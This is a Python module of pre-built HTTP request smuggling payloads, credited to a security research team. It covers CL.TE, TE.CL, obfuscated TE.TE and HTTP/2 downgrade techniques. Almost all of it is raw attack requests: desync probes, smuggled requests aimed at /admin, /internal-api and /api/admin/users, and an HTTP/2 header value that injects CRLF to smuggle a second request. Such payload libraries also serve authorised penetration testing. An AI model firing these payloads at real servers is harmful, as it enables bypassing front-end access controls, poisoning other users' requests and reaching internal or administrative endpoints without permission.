"""
HTTP Request Smuggling Payloads.

Pre-built payloads for each smuggling technique.

Author: V-8 Security Research Team
"""

from enum import Enum
from typing import Any, Dict, List, Optional
from dataclasses import dataclass, field


class SmugglingTechnique(Enum):
    """Smuggling technique types."""
    CL_TE = "cl_te"      # Front uses CL, Back uses TE
    TE_CL = "te_cl"      # Front uses TE, Back uses CL
    H2_CL = "h2_cl"      # HTTP/2 to HTTP/1.1 with CL manipulation
    H2_TE = "h2_te"      # HTTP/2 with TE confusion
    TE_TE = "te_te"      # TE obfuscation (both support TE but parse differently)


@dataclass
class SmugglingPayload:
    """A smuggling payload with metadata."""
    name: str
    technique: SmugglingTechnique
    raw_request: bytes
    description: str
    expected_behavior: str  # What indicates success
    h2_headers: Optional[Dict[str, str]] = field(default_factory=dict)  # HTTP/2 pseudo-headers for H2 smuggling


# ============================================================================
# CL.TE Payloads - Front uses Content-Length, Back uses Transfer-Encoding
# ============================================================================

CL_TE_PAYLOADS: List[SmugglingPayload] = [
    SmugglingPayload(
        name="cl_te_basic",
        technique=SmugglingTechnique.CL_TE,
        raw_request=(
            b"POST / HTTP/1.1\r\n"
            b"Host: TARGET\r\n"
            b"Content-Type: application/x-www-form-urlencoded\r\n"
            b"Content-Length: 6\r\n"
            b"Transfer-Encoding: chunked\r\n"
            b"\r\n"
            b"0\r\n"
            b"\r\n"
            b"G"
        ),
        description="Basic CL.TE probe - Front sees 6 bytes, Back sees chunked 0",
        expected_behavior="Next request returns 400/timeout or different behavior"
    ),
    SmugglingPayload(
        name="cl_te_timing",
        technique=SmugglingTechnique.CL_TE,
        raw_request=(
            b"POST / HTTP/1.1\r\n"
            b"Host: TARGET\r\n"
            b"Content-Type: application/x-www-form-urlencoded\r\n"
            b"Content-Length: 4\r\n"
            b"Transfer-Encoding: chunked\r\n"
            b"\r\n"
            b"5e\r\n"
            b"GPOST / HTTP/1.1\r\n"
            b"Content-Type: application/x-www-form-urlencoded\r\n"
            b"Content-Length: 15\r\n"
            b"\r\n"
            b"x=1\r\n"
            b"0\r\n"
            b"\r\n"
        ),
        description="CL.TE with embedded request - causes timeout on next request",
        expected_behavior="Next request times out waiting for body"
    ),
    SmugglingPayload(
        name="cl_te_differential",
        technique=SmugglingTechnique.CL_TE,
        raw_request=(
            b"POST / HTTP/1.1\r\n"
            b"Host: TARGET\r\n"
            b"Content-Length: 35\r\n"
            b"Transfer-Encoding: chunked\r\n"
            b"\r\n"
            b"0\r\n"
            b"\r\n"
            b"GET /404path HTTP/1.1\r\n"
            b"X: X"
        ),
        description="CL.TE differential - smuggles GET to 404 path",
        expected_behavior="Next request returns 404 instead of expected response"
    ),
]


# ============================================================================
# TE.CL Payloads - Front uses Transfer-Encoding, Back uses Content-Length
# ============================================================================

TE_CL_PAYLOADS: List[SmugglingPayload] = [
    SmugglingPayload(
        name="te_cl_basic",
        technique=SmugglingTechnique.TE_CL,
        raw_request=(
            b"POST / HTTP/1.1\r\n"
            b"Host: TARGET\r\n"
            b"Content-Type: application/x-www-form-urlencoded\r\n"
            b"Content-Length: 4\r\n"
            b"Transfer-Encoding: chunked\r\n"
            b"\r\n"
            b"5c\r\n"
            b"GPOST / HTTP/1.1\r\n"
            b"Content-Type: application/x-www-form-urlencoded\r\n"
            b"Content-Length: 15\r\n"
            b"\r\n"
            b"x=1\r\n"
            b"0\r\n"
            b"\r\n"
        ),
        description="Basic TE.CL - Front processes chunked, Back uses CL=4",
        expected_behavior="Next request starts with 'GPOST' causing error"
    ),
    SmugglingPayload(
        name="te_cl_timing",
        technique=SmugglingTechnique.TE_CL,
        raw_request=(
            b"POST / HTTP/1.1\r\n"
            b"Host: TARGET\r\n"
            b"Content-Length: 6\r\n"
            b"Transfer-Encoding: chunked\r\n"
            b"\r\n"
            b"0\r\n"
            b"\r\n"
            b"X"
        ),
        description="TE.CL timing probe",
        expected_behavior="Backend waits for more data, timeout"
    ),
]


# ============================================================================
# TE.TE Payloads - Both support TE but parse obfuscated TE differently
# ============================================================================

TE_TE_PAYLOADS: List[SmugglingPayload] = [
    SmugglingPayload(
        name="te_te_obfuscation_1",
        technique=SmugglingTechnique.TE_TE,
        raw_request=(
            b"POST / HTTP/1.1\r\n"
            b"Host: TARGET\r\n"
            b"Content-Length: 4\r\n"
            b"Transfer-Encoding: chunked\r\n"
            b"Transfer-Encoding: x\r\n"  # Obfuscated
            b"\r\n"
            b"5c\r\n"
            b"GPOST / HTTP/1.1\r\n"
            b"Content-Type: application/x-www-form-urlencoded\r\n"
            b"Content-Length: 15\r\n"
            b"\r\n"
            b"x=1\r\n"
            b"0\r\n"
            b"\r\n"
        ),
        description="TE.TE with double Transfer-Encoding",
        expected_behavior="One server ignores obfuscated TE"
    ),
    SmugglingPayload(
        name="te_te_tab",
        technique=SmugglingTechnique.TE_TE,
        raw_request=(
            b"POST / HTTP/1.1\r\n"
            b"Host: TARGET\r\n"
            b"Content-Length: 4\r\n"
            b"Transfer-Encoding:\tchunked\r\n"  # Tab before value
            b"\r\n"
            b"5c\r\n"
            b"GPOST / HTTP/1.1\r\n"
            b"Content-Type: application/x-www-form-urlencoded\r\n"
            b"Content-Length: 15\r\n"
            b"\r\n"
            b"x=1\r\n"
            b"0\r\n"
            b"\r\n"
        ),
        description="TE with tab separator",
        expected_behavior="Parser difference on tab handling"
    ),
    SmugglingPayload(
        name="te_te_newline",
        technique=SmugglingTechnique.TE_TE,
        raw_request=(
            b"POST / HTTP/1.1\r\n"
            b"Host: TARGET\r\n"
            b"Content-Length: 4\r\n"
            b"Transfer-Encoding: chunked\r\n"
            b" \r\n"  # Continuation line
            b"\r\n"
            b"5c\r\n"
            b"GPOST / HTTP/1.1\r\n"
            b"Content-Type: application/x-www-form-urlencoded\r\n"
            b"Content-Length: 15\r\n"
            b"\r\n"
            b"x=1\r\n"
            b"0\r\n"
            b"\r\n"
        ),
        description="TE with continuation line",
        expected_behavior="Parser difference on line continuation"
    ),
]


# ============================================================================
# H2 Payloads - HTTP/2 specific smuggling
# ============================================================================

H2_PAYLOADS: List[SmugglingPayload] = [
    # H2.CL: Inject Content-Length header in HTTP/2 request.
    # HTTP/2 normally doesn't use CL, but some backends re-add it during H2->H1 downgrade.
    # The raw_request is the HTTP/1.1 smuggled body that follows the H2 HEADERS frame.
    SmugglingPayload(
        name="h2_cl_injection",
        technique=SmugglingTechnique.H2_CL,
        raw_request=(
            b"0\r\n"
            b"\r\n"
            b"GET /admin HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Content-Length: 0\r\n"
            b"\r\n"
        ),
        description="HTTP/2 Content-Length header injection via H2->H1 downgrade",
        expected_behavior="Backend sees smuggled GET /admin in H1 translation",
        h2_headers={
            ":method": "POST",
            ":path": "/",
            "content-length": "0",
            "transfer-encoding": "chunked",
        },
    ),
    SmugglingPayload(
        name="h2_cl_body_mismatch",
        technique=SmugglingTechnique.H2_CL,
        raw_request=(
            b"GET /internal-api HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"\r\n"
        ),
        description="H2 CL mismatch: Content-Length shorter than actual body",
        expected_behavior="Leftover bytes parsed as new request by backend",
        h2_headers={
            ":method": "POST",
            ":path": "/",
            "content-length": "4",
        },
    ),
    # H2.TE: Inject Transfer-Encoding in HTTP/2 (prohibited by RFC 7540 but some proxies pass it)
    SmugglingPayload(
        name="h2_te_injection",
        technique=SmugglingTechnique.H2_TE,
        raw_request=(
            b"0\r\n"
            b"\r\n"
            b"GET /admin HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"\r\n"
        ),
        description="HTTP/2 Transfer-Encoding injection via header smuggling",
        expected_behavior="Backend processes smuggled request after chunked terminator",
        h2_headers={
            ":method": "POST",
            ":path": "/",
            "transfer-encoding": "chunked",
        },
    ),
    SmugglingPayload(
        name="h2_te_obfuscated",
        technique=SmugglingTechnique.H2_TE,
        raw_request=(
            b"0\r\n"
            b"\r\n"
            b"POST /api/admin/users HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Content-Type: application/json\r\n"
            b"Content-Length: 2\r\n"
            b"\r\n"
            b"{}"
        ),
        description="H2 TE with obfuscated Transfer-Encoding header name",
        expected_behavior="Proxy passes TE header despite H2 prohibition",
        h2_headers={
            ":method": "POST",
            ":path": "/",
            "Transfer-Encoding": "chunked",  # Capitalized to bypass some filters
        },
    ),
    # H2 CRLF injection in header value
    SmugglingPayload(
        name="h2_header_crlf",
        technique=SmugglingTechnique.H2_CL,
        raw_request=b"",
        description="H2 header value CRLF injection for request smuggling",
        expected_behavior="CRLF in H2 header value causes H1 header injection after downgrade",
        h2_headers={
            ":method": "GET",
            ":path": "/",
            "x-custom": "value\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nGET /admin HTTP/1.1\r\nHost: localhost\r\n\r\n",
        },
    ),
]


# ============================================================================
# Consolidated exports
# ============================================================================

SMUGGLING_PAYLOADS: Dict[SmugglingTechnique, List[SmugglingPayload]] = {
    SmugglingTechnique.CL_TE: CL_TE_PAYLOADS,
    SmugglingTechnique.TE_CL: TE_CL_PAYLOADS,
    SmugglingTechnique.TE_TE: TE_TE_PAYLOADS,
    SmugglingTechnique.H2_CL: H2_PAYLOADS,
    SmugglingTechnique.H2_TE: H2_PAYLOADS,
}


def get_payloads_for_technique(technique: SmugglingTechnique) -> List[SmugglingPayload]:
    """Get all payloads for a specific technique."""
    return SMUGGLING_PAYLOADS.get(technique, [])


def get_all_payloads() -> List[SmugglingPayload]:
    """Get all smuggling payloads."""
    all_payloads = []
    for payloads in SMUGGLING_PAYLOADS.values():
        all_payloads.extend(payloads)
    return all_payloads


__all__ = [
    'SmugglingTechnique',
    'SmugglingPayload',
    'SMUGGLING_PAYLOADS',
    'get_payloads_for_technique',
    'get_all_payloads',
]
